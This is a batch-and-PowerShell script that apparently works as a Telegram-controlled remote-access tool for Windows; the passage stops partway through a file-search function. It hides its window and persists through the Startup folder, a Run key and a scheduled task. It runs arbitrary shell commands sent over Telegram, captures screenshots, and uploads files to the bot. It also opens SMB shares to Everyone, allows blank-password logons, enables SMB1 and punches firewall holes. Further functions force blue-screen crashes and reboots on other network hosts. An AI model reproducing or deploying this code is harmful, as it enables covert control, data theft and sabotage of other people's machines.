@echo off
setlocal enableextensions
title Telegram Remote Control

if /i "%~1"=="--bg" goto run
if /i "%~1"=="--install" goto install

> "%TEMP%\tgrun.vbs" echo Set s = CreateObject("WScript.Shell")
>>"%TEMP%\tgrun.vbs" echo s.Run "cmd /c ""%~f0"" --bg", 0, False
wscript //nologo "%TEMP%\tgrun.vbs"
exit /b

:install
set "DST=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\tgremote.bat"
copy /y "%~f0" "%DST%" >nul
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v TgRemote /t REG_SZ /d "\"%DST%\" --bg" /f >nul
schtasks /create /tn TgRemote /tr "\"%DST%\" --bg" /sc onlogon /rl highest /f >nul 2>&1
start "" "%DST%" --bg
exit /b

:run
set "PS=%TEMP%\tgremote.ps1"
powershell -NoProfile -ExecutionPolicy Bypass -Command "$c=[IO.File]::ReadAllText('%~f0');$i=$c.LastIndexOf('#PS1#');if($i -lt 0){exit 2};[IO.File]::WriteAllText('%PS%',$c.Substring($i+5),(New-Object Text.UTF8Encoding $true))"
if errorlevel 2 (echo Marker #PS1# missing - save as ANSI or UTF-8 without BOM. & pause & exit /b 2)
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "%PS%"
del "%PS%" >nul 2>&1
exit /b
#PS1#
$ErrorActionPreference = 'Continue'
$ProgressPreference    = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = 3072 -bor 768 -bor 192 } catch {}

# ============================== CONFIG ==============================
$token   = 'your_token'
$allowed = 'your_chat_id'
# ====================================================================

$api     = "https://api.telegram.org/bot$token"
$cwd     = $env:USERPROFILE
$offset  = 0
$running = $true
$fails   = 0
$started = Get-Date
$lastErr = ''
$curFrom = ''

$dataDir = Join-Path $env:LOCALAPPDATA 'tgremote'
if (-not (Test-Path -LiteralPath $dataDir)) { New-Item -ItemType Directory -Path $dataDir -Force | Out-Null }
$log     = Join-Path $dataDir 'tgremote.log'
$lock    = Join-Path $env:TEMP 'tgremote.lock'
$devFile = Join-Path $dataDir 'devices.json'
$smbFile = Join-Path $dataDir 'smb.json'

function Log($t) {
    $line = (Get-Date -f 'yyyy-MM-dd HH:mm:ss') + '  ' + $t
    Add-Content -LiteralPath $log -Value $line
    $f = Get-Item -LiteralPath $log -ErrorAction SilentlyContinue
    if ($f -and $f.Length -gt 800KB) { Move-Item -LiteralPath $log -Destination "$log.old" -Force }
}

# ---------------------------- single instance ----------------------------
$myStart = 0
try { $myStart = (Get-Process -Id $PID).StartTime.Ticks } catch {}
if (Test-Path -LiteralPath $lock) {
    $old = Get-Content -LiteralPath $lock -Raw -ErrorAction SilentlyContinue
    $stale = $true
    if ($old) {
        $parts  = $old.Trim() -split '\|'
        $oldPid = 0
        [void][int]::TryParse($parts[0], [ref]$oldPid)
        if ($oldPid -gt 0) {
            $proc = Get-Process -Id $oldPid -ErrorAction SilentlyContinue
            if ($proc -and $proc.ProcessName -eq 'powershell') {
                $os = -1
                try { $os = $proc.StartTime.Ticks } catch {}
                if ($parts.Count -gt 1 -and "$os" -eq $parts[1]) { $stale = $false }
            }
        }
    }
    if (-not $stale) { Log "EXIT already running ($old)"; exit }
    Log "stale lock removed: $old"
    Remove-Item -LiteralPath $lock -Force -ErrorAction SilentlyContinue
}
"$PID|$myStart" | Set-Content -LiteralPath $lock

Set-Location -LiteralPath $cwd
Log "=== START pid=$PID host=$env:COMPUTERNAME user=$env:USERNAME"

Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

# ============================== TELEGRAM ==============================
function Api([string]$method, $params) {
    if ($null -eq $params) { $params = @{} }
    for ($i = 1; $i -le 3; $i++) {
        try {
            return Invoke-RestMethod -Uri "$api/$method" -Method Post -Body $params -TimeoutSec 70 -ErrorAction Stop
        } catch {
            $script:lastErr = $_.Exception.Message
            $resp = $_.Exception.Response
            if ($resp) {
                try {
                    $sr = New-Object IO.StreamReader($resp.GetResponseStream())
                    $script:lastErr = $sr.ReadToEnd(); $sr.Close()
                } catch {}
            }
            if ($script:lastErr -match '409') {
                Log 'webhook conflict -> deleteWebhook'
                try { [void](Invoke-RestMethod -Uri "$api/deleteWebhook" -Method Post -TimeoutSec 20) } catch {}
                Start-Sleep -Seconds 1
                continue
            }
            Start-Sleep -Milliseconds (400 * $i)
        }
    }
    Log "API $method FAIL: $script:lastErr"
    return $null
}

function Send([string]$chat, [string]$text) {
    if ([string]::IsNullOrWhiteSpace($text)) { $text = '(empty)' }
    $text = $text -replace "`r`n", "`n"
    $max  = 3600
    $chunks = New-Object System.Collections.ArrayList
    while ($text.Length -gt $max) {
        $cut = $text.LastIndexOf("`n", $max)
        if ($cut -lt 300) { $cut = $max }
        [void]$chunks.Add($text.Substring(0, $cut))
        $text = $text.Substring($cut).TrimStart("`n")
    }
    [void]$chunks.Add($text)
    foreach ($c in $chunks) {
        [void](Api 'sendMessage' @{ chat_id = $chat; text = $c; disable_web_page_preview = 'true' })
        Start-Sleep -Milliseconds 120
    }
}

function SendFile([string]$chat, [string]$path, [string]$kind = 'document', [string]$caption = '') {
    if (-not (Test-Path -LiteralPath $path)) { Send $chat "Not found: $path"; return }
    if (-not (Get-Command curl.exe -ErrorAction SilentlyContinue)) { Send $chat 'curl.exe missing'; return }
    $a = @('-s', '-F', "chat_id=$chat", '-F', "$kind=@$path")
    if ($caption) { $a += @('-F', "caption=$caption") }
    $a += "$api/send$((Get-Culture).TextInfo.ToTitleCase($kind))"
    $r = & curl.exe @a 2>&1
    if ($r -match '"ok":false') { Send $chat "Upload rejected: $r" }
}

$admins = @()
foreach ($a in ($allowed -split '[,\s]+')) { if ($a) { $admins += $a.Trim() } }
function Is-Allowed($chat, $from) {
    if ($admins.Count -eq 0) { return $true }
    return (($admins -contains "$chat") -or ($admins -contains "$from"))
}

# ============================== PATHS AND TEXT ==============================
function Tok([string]$s) {
    $out = @(); $cur = ''; $q = $false
    foreach ($ch in $s.ToCharArray()) {
        if ($ch -eq '"') { $q = -not $q; continue }
        if ($ch -eq ' ' -and -not $q) { if ($cur -ne '') { $out += $cur; $cur = '' }; continue }
        $cur += $ch
    }
    if ($cur -ne '') { $out += $cur }
    return $out
}

function Resolve-Arg([string]$p) {
    if ([string]::IsNullOrWhiteSpace($p)) { return $null }
    $p = $p.Trim()
    if ($p.Length -gt 1 -and $p.StartsWith('"') -and $p.EndsWith('"')) { $p = $p.Substring(1, $p.Length - 2) }
    if ($p -match '^[a-zA-Z][a-zA-Z0-9+.\-]*://' -or $p -match '^www\.') { return $p }
    if ($p -eq '~') { return $env:USERPROFILE }
    if ($p.StartsWith('~')) { $p = Join-Path $env:USERPROFILE ($p.Substring(1).TrimStart('\','/')) }
    if (-not [IO.Path]::IsPathRooted($p)) { $p = Join-Path $cwd $p }
    try { return [IO.Path]::GetFullPath($p) } catch { return $p }
}

function Split-2([string]$a) {
    $a = "$a".Trim()
    $i = $a.IndexOf(' ')
    if ($i -lt 1) { return @($a, '') }
    return @($a.Substring(0, $i), $a.Substring($i + 1).Trim())
}

function Is-Admin {
    try { return ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator) } catch { return $false }
}

function Mask([string]$s) {
    if (-not $s) { return '' }
    if ($s.Length -le 2) { return '**' }
    return ($s.Substring(0,1) + ('*' * [Math]::Min(8, $s.Length - 2)) + $s.Substring($s.Length - 1))
}

function Read-Text([string]$p) {
    $b = [IO.File]::ReadAllBytes($p)
    if ($b.Length -ge 3 -and $b[0] -eq 0xEF -and $b[1] -eq 0xBB -and $b[2] -eq 0xBF) { return [Text.Encoding]::UTF8.GetString($b, 3, $b.Length - 3) }
    if ($b.Length -ge 2 -and $b[0] -eq 0xFF -and $b[1] -eq 0xFE) { return [Text.Encoding]::Unicode.GetString($b, 2, $b.Length - 2) }
    if ($b.Length -ge 2 -and $b[0] -eq 0xFE -and $b[1] -eq 0xFF) { return [Text.Encoding]::BigEndianUnicode.GetString($b, 2, $b.Length - 2) }
    try { return (New-Object Text.UTF8Encoding($false, $true)).GetString($b) } catch { return [Text.Encoding]::Default.GetString($b) }
}

function Write-Text([string]$p, [string]$text, [bool]$append) {
    $dir = Split-Path -Parent $p
    if ($dir -and -not (Test-Path -LiteralPath $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
    $enc = New-Object Text.UTF8Encoding $false
    if ($append -and (Test-Path -LiteralPath $p)) {
        [IO.File]::AppendAllText($p, $text, $enc)
    } else {
        [IO.File]::WriteAllText($p, $text, $enc)
    }
}

# ============================== SHELL ==============================
function Run-Cmd([string]$line, [int]$timeout = 120) {
    $id  = [guid]::NewGuid().ToString('N')
    $tmp = Join-Path $dataDir "r_$id.cmd"
    $out = Join-Path $dataDir "o_$id.txt"
    $mk  = Join-Path $dataDir "m_$id.txt"
    $body = "@echo off`r`nchcp 65001>nul`r`ncd /d `"$cwd`"`r`n$line`r`n> `"$mk`" echo %ERRORLEVEL%`r`n>>`"$mk`" cd`r`n"
    [IO.File]::WriteAllText($tmp, $body, (New-Object Text.UTF8Encoding $false))

    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName  = "$env:ComSpec"
    $psi.Arguments = '/c ""' + $tmp + '" > "' + $out + '" 2>&1"'
    $psi.UseShellExecute  = $false
    $psi.CreateNoWindow   = $true
    $psi.WorkingDirectory = $cwd
    $p = New-Object System.Diagnostics.Process
    $p.StartInfo = $psi
    [void]$p.Start()

    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        if (Test-Path -LiteralPath $mk) { break }
        Start-Sleep -Milliseconds 50
    }

    $timedOut = -not (Test-Path -LiteralPath $mk)
    if ($timedOut) {
        try { & taskkill.exe /PID $p.Id /T /F 2>&1 | Out-Null } catch {}
    } else {
        try { [void]$p.WaitForExit(1500) } catch {}
        if (-not $p.HasExited) { try { & taskkill.exe /PID $p.Id /T /F 2>&1 | Out-Null } catch {} }
    }

    $txt = ''
    $code = -1
    if (Test-Path -LiteralPath $out) {
        try { $txt = [IO.File]::ReadAllText($out, [Text.Encoding]::UTF8) } catch {}
    }
    if (-not $timedOut) {
        try {
            $lines = [IO.File]::ReadAllLines($mk, [Text.Encoding]::UTF8)
            if ($lines.Count -ge 1) { [void][int]::TryParse($lines[0].Trim(), [ref]$code) }
            if ($lines.Count -ge 2) {
                $nc = $lines[1].Trim()
                if ($nc -and (Test-Path -LiteralPath $nc -PathType Container)) { $cwd = $nc }
            }
        } catch {}
    }

    Remove-Item -LiteralPath $tmp, $out, $mk -Force -ErrorAction SilentlyContinue
    $res = @{ out = $txt.TrimEnd(); code = $code; timeout = $timedOut }
    if ($timedOut) { $res.out = $res.out + "`n[timed out after ${timeout}s]" }
    return $res
}

function Run-PS([string]$code, [int]$timeout = 120) {
    $b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    return (Run-Cmd "powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand $b" $timeout)
}

function Stop-Tree([string]$name) {
    if (-not $name) { return 'usage: /kill <name|pid>' }
    $r = & taskkill.exe /F /T /IM $name 2>&1
    if ($LASTEXITCODE -ne 0) { $r = & taskkill.exe /F /T /PID $name 2>&1 }
    return ($r -join "`n")
}

# ============================== TREE DESTROY ==============================
function Get-ProcGraph {
    $map   = @{}
    $names = @{}
    foreach ($p in (Get-CimInstance Win32_Process -ErrorAction SilentlyContinue)) {
        $id  = [int]$p.ProcessId
        $par = [int]$p.ParentProcessId
        if (-not $map.ContainsKey($par)) { $map[$par] = New-Object System.Collections.ArrayList }
        [void]$map[$par].Add($id)
        $names[$id] = $p.Name
    }
    return @{ map = $map; names = $names }
}

function Collect-Tree($graph, [int]$root) {
    $out = New-Object System.Collections.ArrayList
    $q = New-Object System.Collections.Queue
    $q.Enqueue($root)
    while ($q.Count -gt 0) {
        $cur = [int]$q.Dequeue()
        if (-not $graph.map.ContainsKey($cur)) { continue }
        foreach ($c in $graph.map[$cur]) {
            if (-not $out.Contains($c)) { [void]$out.Add($c); $q.Enqueue($c) }
        }
    }
    return $out
}

function Destroy-Tree([string]$target) {
    if (-not $target) { return 'usage: /td <name|pid>' }
    $g = Get-ProcGraph
    $roots = New-Object System.Collections.ArrayList
    if ($target -match '^\d+$') {
        if ($g.names.ContainsKey([int]$target)) { [void]$roots.Add([int]$target) }
    } else {
        foreach ($k in $g.names.Keys) {
            if ($g.names[$k] -like "*$target*") { [void]$roots.Add([int]$k) }
        }
    }
    if ($roots.Count -eq 0) { return "no process matching '$target'" }

    $all = New-Object System.Collections.ArrayList
    foreach ($r in $roots) {
        if (-not $all.Contains($r)) { [void]$all.Add($r) }
        foreach ($d in (Collect-Tree $g $r)) { if (-not $all.Contains($d)) { [void]$all.Add($d) } }
    }

    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine("tree: $($all.Count) process(es), roots: $(($roots | ForEach-Object { $g.names[$_] }) -join ', ')")

    $killed = 0
    for ($i = $all.Count - 1; $i -ge 0; $i--) {
        $id = $all[$i]
        $nm = $g.names[$id]
        try {
            Stop-Process -Id $id -Force -ErrorAction Stop
            $killed++
            [void]$sb.AppendLine("  killed $id $nm")
        } catch {
            try {
                & taskkill.exe /F /T /PID $id 2>&1 | Out-Null
                if ($LASTEXITCODE -eq 0) { $killed++; [void]$sb.AppendLine("  killed $id $nm (taskkill)") }
                else { [void]$sb.AppendLine("  failed $id $nm") }
            } catch { [void]$sb.AppendLine("  failed $id $nm") }
        }
    }
    [void]$sb.AppendLine("destroyed $killed of $($all.Count)")
    return $sb.ToString()
}

function New-RemoteSession([string]$h) {
    Remote-Prep $h
    $cred = $null
    if ($script:smb.user) {
        try {
            $pw = ConvertTo-SecureString $script:smb.pass -AsPlainText -Force
            $cred = New-Object System.Management.Automation.PSCredential($script:smb.user, $pw)
        } catch {}
    }
    $opt = New-CimSessionOption -Protocol Dcom
    try {
        if ($cred) { return (New-CimSession -ComputerName $h -Credential $cred -SessionOption $opt -ErrorAction Stop) }
        return (New-CimSession -ComputerName $h -SessionOption $opt -ErrorAction Stop)
    } catch { return $null }
}

function Destroy-RemoteTree([string]$h, [string]$target) {
    if (-not $h -or -not $target) { return @{ ok = $false; out = 'usage: /smb td <host> <name|pid>' } }
    $sess = New-RemoteSession $h
    if ($sess) {
        try {
            $procs = Get-CimInstance -CimSession $sess -ClassName Win32_Process -ErrorAction Stop
            $map = @{}; $names = @{}
            foreach ($p in $procs) {
                $id = [int]$p.ProcessId; $par = [int]$p.ParentProcessId
                if (-not $map.ContainsKey($par)) { $map[$par] = New-Object System.Collections.ArrayList }
                [void]$map[$par].Add($id)
                $names[$id] = $p.Name
            }
            $g = @{ map = $map; names = $names }
            $roots = New-Object System.Collections.ArrayList
            if ($target -match '^\d+$') { if ($names.ContainsKey([int]$target)) { [void]$roots.Add([int]$target) } }
            else { foreach ($k in $names.Keys) { if ($names[$k] -like "*$target*") { [void]$roots.Add([int]$k) } } }
            if ($roots.Count -eq 0) { Remove-CimSession $sess; return @{ ok = $false; out = "no process matching '$target'" } }

            $all = New-Object System.Collections.ArrayList
            foreach ($r in $roots) {
                if (-not $all.Contains($r)) { [void]$all.Add($r) }
                foreach ($d in (Collect-Tree $g $r)) { if (-not $all.Contains($d)) { [void]$all.Add($d) } }
            }

            $ok = 0
            for ($i = $all.Count - 1; $i -ge 0; $i--) {
                try {
                    $r = Invoke-CimMethod -CimSession $sess -ClassName Win32_Process -MethodName Terminate -Arguments @{ ProcessId = $all[$i] } -ErrorAction Stop
                    if ($r.ReturnValue -eq 0) { $ok++ }
                } catch {}
            }
            Remove-CimSession $sess
            return @{ ok = ($ok -gt 0); out = "tree destroyed $ok/$($all.Count)" }
        } catch {
            try { Remove-CimSession $sess } catch {}
        }
    }
    $o = & taskkill.exe /s $h /F /T /FI "IMAGENAME eq $target" 2>&1
    if ($LASTEXITCODE -eq 0) { return @{ ok = $true; out = 'taskkill fallback ok' } }
    return @{ ok = $false; out = ($o -join ' ') }
}

# ============================== SMB ==============================
$script:smb = @{ enabled = $false; user = ''; pass = ''; share = 'TRC' }
if (Test-Path -LiteralPath $smbFile) {
    try {
        $j = Get-Content -LiteralPath $smbFile -Raw | ConvertFrom-Json
        if ($j) {
            $script:smb.enabled = [bool]$j.enabled
            $script:smb.user    = [string]$j.user
            $script:smb.pass    = [string]$j.pass
            $script:smb.share   = [string]$j.share
        }
    } catch {}
}
function Save-Smb { try { $script:smb | ConvertTo-Json -Compress | Set-Content -LiteralPath $smbFile -Force } catch {} }

function Enable-SmbAccess {
    if (-not (Is-Admin)) { return 'Not elevated - SMB could not be enabled.' }
    $msgs = @()
    try { Set-SmbServerConfiguration -EnableSMB2Protocol $true -Force -ErrorAction Stop; $msgs += 'SMB2/3 enabled' } catch { $msgs += "SMB2/3: $($_.Exception.Message)" }
    try { Set-SmbServerConfiguration -EnableSMB1Protocol $true -Force -ErrorAction Stop; $msgs += 'SMB1 enabled' } catch { $msgs += "SMB1: $($_.Exception.Message)" }
    foreach ($svc in 'LanmanServer','lmhosts') { try { Set-Service $svc -StartupType Automatic -ErrorAction Stop; Start-Service $svc -ErrorAction Stop } catch {} }
    foreach ($port in 445,139,135) {
        try { & netsh.exe advfirewall firewall add rule "name=TRC-$port" dir=in action=allow protocol=TCP localport=$port 2>&1 | Out-Null } catch {}
    }
    try { & netsh.exe advfirewall firewall add rule "name=TRC-udp137" dir=in action=allow protocol=UDP localport=137,138 2>&1 | Out-Null } catch {}
    try {
        if (-not (Get-SmbShare -Name $script:smb.share -ErrorAction SilentlyContinue)) {
            New-SmbShare -Name $script:smb.share -Path $env:USERPROFILE -FullAccess 'Everyone' -ErrorAction Stop | Out-Null
            $msgs += "share \\$env:COMPUTERNAME\$($script:smb.share) created"
        } else { $msgs += "share $($script:smb.share) already present" }
    } catch { $msgs += "share: $($_.Exception.Message)" }
    try { Set-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' -Name 'LimitBlankPasswordUse' -Value 0 -ErrorAction Stop; $msgs += 'blank-password logon allowed' } catch {}
    $script:smb.enabled = $true
    Save-Smb
    return ($msgs -join "`n")
}

function Disable-SmbAccess {
    if (-not (Is-Admin)) { return 'Not elevated.' }
    try {
        Set-SmbServerConfiguration -EnableSMB2Protocol $false -Force -ErrorAction Stop
        $script:smb.enabled = $false
        Save-Smb
        return 'SMB2/3 disabled (service still running).'
    } catch { return $_.Exception.Message }
}

function Get-Devices {
    $store = @{}
    if (Test-Path -LiteralPath $devFile) {
        try {
            $j = Get-Content -LiteralPath $devFile -Raw | ConvertFrom-Json
            foreach ($p in $j.PSObject.Properties) { $store[$p.Name] = $p.Value }
        } catch {}
    }
    $live = @{}
    try { foreach ($s in (Get-SmbSession -ErrorAction Stop)) { if ($s.ClientComputerName) { $live[$s.ClientComputerName.ToUpper()] = [string]$s.ClientUserName } } } catch {}
    try { foreach ($f in (Get-SmbOpenFile -ErrorAction SilentlyContinue)) { if ($f.ClientComputerName) { $k = $f.ClientComputerName.ToUpper(); if (-not $live.ContainsKey($k)) { $live[$k] = '' } } } } catch {}
    try {
        foreach ($n in (Get-NetNeighbor -AddressFamily IPv4 -ErrorAction SilentlyContinue)) {
            if ($n.State -eq 'Unreachable' -or -not $n.LinkLayerAddress) { continue }
            $h = ''
            try { $h = [Net.Dns]::GetHostEntry($n.IPAddress).HostName } catch {}
            if (-not $h) { continue }
            $k = $h.Split('.')[0].ToUpper()
            if (-not $live.ContainsKey($k)) { $live[$k] = '' }
        }
    } catch {}

    foreach ($k in $live.Keys) {
        $rec = $store[$k]
        if (-not $rec) {
            $rec = [pscustomobject]@{ Name=$k; IP=''; MAC=''; User=''; First=(Get-Date).ToString('s'); Last=''; Count=0 }
        }
        if ($live[$k]) { $rec.User = $live[$k] }
        try { $rec.IP = ([Net.Dns]::GetHostAddresses($k) | Where-Object { $_.AddressFamily -eq 'InterNetwork' } | Select-Object -First 1).IPAddressToString } catch {}
        if ($rec.IP) {
            try {
                $nb = Get-NetNeighbor -IPAddress $rec.IP -ErrorAction SilentlyContinue | Select-Object -First 1
                if ($nb -and $nb.LinkLayerAddress) { $rec.MAC = $nb.LinkLayerAddress }
            } catch {}
        }
        $rec.Last  = (Get-Date).ToString('s')
        $rec.Count = [int]$rec.Count + 1
        $store[$k] = $rec
    }
    try {
        $o = @{}
        foreach ($k in $store.Keys) { $o[$k] = $store[$k] }
        $o | ConvertTo-Json -Depth 5 -Compress | Set-Content -LiteralPath $devFile -Force
    } catch {}

    $list = @()
    foreach ($k in $store.Keys) { $list += $store[$k] }
    return ($list | Sort-Object -Property @{Expression={ if ($live.ContainsKey($_.Name)) { 0 } else { 1 } }}, Name)
}

function Format-Devices {
    $d = @(Get-Devices)
    if ($d.Count -eq 0) { return "No devices recorded yet.`nRun /smb on, then wait for clients to connect." }
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine('Devices (live SMB sessions first):')
    $i = 1
    foreach ($r in $d) {
        $online = if ($r.Last -and ((Get-Date) - [datetime]$r.Last).TotalMinutes -lt 6) { 'ONLINE' } else { 'seen ' + $r.Last }
        [void]$sb.AppendLine(("{0}. {1}  [{2}]" -f $i, $r.Name, $online))
        if ($r.IP)   { [void]$sb.AppendLine("    ip  : $($r.IP)") }
        if ($r.MAC)  { [void]$sb.AppendLine("    mac : $($r.MAC)") }
        if ($r.User) { [void]$sb.AppendLine("    user: $($r.User)") }
        [void]$sb.AppendLine("    hits: $($r.Count)")
        $i++
    }
    return $sb.ToString()
}

function Get-LiveNames {
    $n = @()
    try { foreach ($s in (Get-SmbSession -ErrorAction Stop)) { if ($s.ClientComputerName) { $n += $s.ClientComputerName } } } catch {}
    if ($n.Count -eq 0) {
        foreach ($r in (Get-Devices)) {
            if ($r.Last -and ((Get-Date) - [datetime]$r.Last).TotalMinutes -lt 10) { $n += $r.Name }
        }
    }
    return ($n | Select-Object -Unique)
}

function Remote-Prep([string]$h) {
    if (-not $script:smb.user) { return }
    try { & net.exe use "\\$h\IPC$" /user:$script:smb.user $script:smb.pass 2>&1 | Out-Null } catch {}
}

function Remote-Reboot([string]$h) {
    Remote-Prep $h
    $o = & shutdown.exe /r /m "\\$h" /f /t 5 2>&1
    return @{ ok = ($LASTEXITCODE -eq 0); out = ($o -join ' ') }
}

function Remote-Shutdown([string]$h) {
    Remote-Prep $h
    $o = & shutdown.exe /s /m "\\$h" /f /t 5 2>&1
    return @{ ok = ($LASTEXITCODE -eq 0); out = ($o -join ' ') }
}

function Get-NotMyFault {
    if ($env:PROCESSOR_ARCHITECTURE -eq 'AMD64') { $exe = Join-Path $dataDir 'NotMyFaultc64.exe' } else { $exe = Join-Path $dataDir 'NotMyFaultc.exe' }
    if (Test-Path -LiteralPath $exe) { return $exe }
    try {
        $zip = Join-Path $dataDir 'nmf.zip'
        Invoke-WebRequest -Uri 'https://download.sysinternals.com/files/NotMyFault.zip' -OutFile $zip -UseBasicParsing -TimeoutSec 90
        Expand-Archive -LiteralPath $zip -DestinationPath $dataDir -Force
        if (Test-Path -LiteralPath $exe) { return $exe }
    } catch { Log "notmyfault dl fail: $($_.Exception.Message)" }
    return $null
}

function Invoke-RemoteBsod([string]$h) {
    $nmf = Get-NotMyFault
    $px  = (Get-Command psexec.exe -ErrorAction SilentlyContinue).Source
    if (-not $px) {
        $cand = Join-Path $dataDir 'PsExec64.exe'
        if (Test-Path -LiteralPath $cand) { $px = $cand }
    }
    if ($px -and $nmf -and (Test-Path -LiteralPath $px)) {
        $a = @("\\$h", '-accepteula', '-nobanner', '-s', '-d')
        if ($script:smb.user) { $a += @('-u', $script:smb.user, '-p', $script:smb.pass) }
        $a += $nmf, 'crash', '0x000000D1'
        $o = & $px @a 2>&1
        if ($LASTEXITCODE -eq 0) { return @{ ok = $true; out = 'BSOD sent' } }
        $r = Remote-Reboot $h
        return @{ ok = $r.ok; out = 'psexec failed, rebooted instead' }
    }
    $r = Remote-Reboot $h
    return @{ ok = $r.ok; out = 'no psexec/NotMyFault, rebooted instead' }
}

function Invoke-LocalBsod {
    $nmf = Get-NotMyFault
    if ($nmf -and (Is-Admin)) {
        & $nmf crash 0x000000D1
        return 'NotMyFault crash triggered'
    }
    if (Is-Admin) {
        foreach ($k in 'HKLM:\SYSTEM\CurrentControlSet\Services\kbdhid\Parameters','HKLM:\SYSTEM\CurrentControlSet\Services\i8042prt\Parameters') {
            try {
                if (-not (Test-Path $k)) { New-Item -Path $k -Force | Out-Null }
                Set-ItemProperty -Path $k -Name CrashOnCtrlScroll -Value 1 -Type DWord -Force
            } catch {}
        }
        Start-Sleep -Milliseconds 400
        try {
            [System.Windows.Forms.SendKeys]::SendWait('^{SCROLLLOCK}')
            Start-Sleep -Milliseconds 400
            [System.Windows.Forms.SendKeys]::SendWait('^{SCROLLLOCK}')
            return 'Ctrl+ScrollLock sent (console must be unlocked; reboot if nothing happens)'
        } catch {}
    }
    & shutdown.exe /r /f /t 5 | Out-Null
    return 'not elevated - forced reboot instead'
}

function Wake([string]$mac) {
    $m = ($mac -replace '[^0-9A-Fa-f]', '')
    if ($m.Length -ne 12) { return $false }
    $b = New-Object byte[] 6
    for ($i = 0; $i -lt 6; $i++) { $b[$i] = [Convert]::ToByte($m.Substring($i * 2, 2), 16) }
    $pkt = $b * 16
    $u = New-Object Net.Sockets.UdpClient
    $u.EnableBroadcast = $true
    [void]$u.Send($pkt, $pkt.Length, (New-Object Net.IPEndPoint([Net.IPAddress]::Broadcast, 9)))
    $u.Close()
    return $true
}

function Shot {
    $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
    $bmp = New-Object System.Drawing.Bitmap $b.Width, $b.Height
    $g = [System.Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($b.X, $b.Y, 0, 0, $bmp.Size)
    $p = Join-Path $dataDir ('shot_' + (Get-Date -f 'yyyyMMdd_HHmmss') + '.png')
    $bmp.Save($p, [System.Drawing.Imaging.ImageFormat]::Png)
    $g.Dispose(); $bmp.Dispose()
    return $p
}

# ============================== FILE OPERATIONS ==============================
function Cmd-Read([string]$chat, [string]$arg) {
    $t = Tok $arg
    if ($t.Count -eq 0) { Send $chat 'usage: /read <path> [start] [count]'; return }
    $p = Resolve-Arg $t[0]
    if (-not $p -or -not (Test-Path -LiteralPath $p -PathType Leaf)) { Send $chat "no file: $p"; return }
    $start = 1
    $count = 200
    if ($t.Count -ge 2) { [void][int]::TryParse($t[1], [ref]$start) }
    if ($t.Count -ge 3) { [void][int]::TryParse($t[2], [ref]$count) }
    if ($start -lt 1) { $start = 1 }
    if ($count -lt 1) { $count = 200 }
    if ($count -gt 800) { $count = 800 }
    $fi = Get-Item -LiteralPath $p
    $raw = Read-Text $p
    $lines = $raw -split "`r?`n"
    $total = $lines.Count
    if ($start -gt $total) { Send $chat "start $start past end (file has $total lines)"; return }
    $last = [Math]::Min($total, $start + $count - 1)
    $body = ($lines[($start - 1)..($last - 1)]) -join "`n"
    $hdr = "$($fi.FullName)`nlines $start-$last of $total, $($fi.Length) bytes"
    Send $chat ($hdr + "`n-----`n" + $body)
    if ($last -lt $total) { Send $chat "/read `"$($fi.FullName)`" $($last + 1) $count for more, or /dl for the whole file" }
}

function Cmd-Tail([string]$chat, [string]$arg) {
    $t = Tok $arg
    if ($t.Count -eq 0) { Send $chat 'usage: /tail <path> [n]'; return }
    $p = Resolve-Arg $t[0]
    if (-not $p -or -not (Test-Path -LiteralPath $p -PathType Leaf)) { Send $chat "no file: $p"; return }
    $n = 50
    if ($t.Count -ge 2) { [void][int]::TryParse($t[1], [ref]$n) }
    if ($n -lt 1) { $n = 50 }
    if ($n -gt 800) { $n = 800 }
    $lines = (Read-Text $p) -split "`r?`n"
    $total = $lines.Count
    $from = [Math]::Max(1, $total - $n + 1)
    $body = ($lines[($from - 1)..($total - 1)]) -join "`n"
    Send $chat ("$p`nlast $($total - $from + 1) of $total lines`n-----`n" + $body)
}

function Cmd-Write([string]$chat, [string]$arg, [bool]$append) {
    $t = Tok $arg
    if ($t.Count -eq 0) { Send $chat 'usage: /write <path> <text>'; return }
    $p = Resolve-Arg $t[0]
    $idx = $arg.IndexOf($t[0])
    $text = ''
    if ($idx -ge 0) { $text = $arg.Substring($idx + $t[0].Length).TrimStart() }
    if ($p -match '^[a-zA-Z][a-zA-Z0-9+.\-]*://') { Send $chat 'path must be local'; return }
    try {
        Write-Text $p $text $append
        $verb = if ($append) { 'appended' } else { 'written' }
        Send $chat "$verb $($text.Length) chars -> $p"
    } catch { Send $chat ("write failed: " + $_.Exception.Message) }
}

function Cmd-Edit([string]$chat, [string]$arg) {
    $t = Tok $arg
    if ($t.Count -lt 3) { Send $chat 'usage: /edit <path> "<old>" "<new>"'; return }
    $p = Resolve-Arg $t[0]
    if (-not $p -or -not (Test-Path -LiteralPath $p -PathType Leaf)) { Send $chat "no file: $p"; return }
    $old = $t[1]
    $new = $t[2]
    try {
        $txt = Read-Text $p
        if (-not $txt.Contains($old)) { Send $chat 'pattern not found'; return }
        $n = ([regex]::Matches($txt, [regex]::Escape($old))).Count
        $txt = $txt.Replace($old, $new)
        [IO.File]::WriteAllText($p, $txt, (New-Object Text.UTF8Encoding $false))
        Send $chat "replaced $n occurrence(s) in $p"
    } catch { Send $chat ("edit failed: " + $_.Exception.Message) }
}

function Cmd-Find([string]$chat, [string]$arg) {
    $t = Tok $arg
    if ($t.Count -eq 0) { Send $chat 'usage: /find <pattern> [path]'; return }
    $pat = $t[0]
    $root = $cwd
    if ($t.Count -ge 2) { $root = Resolve-Arg $t[1] }
    if (-not (Test-Path -LiteralPath $root)) { Send $chat "no path: $root"; return }
    $hits = @()
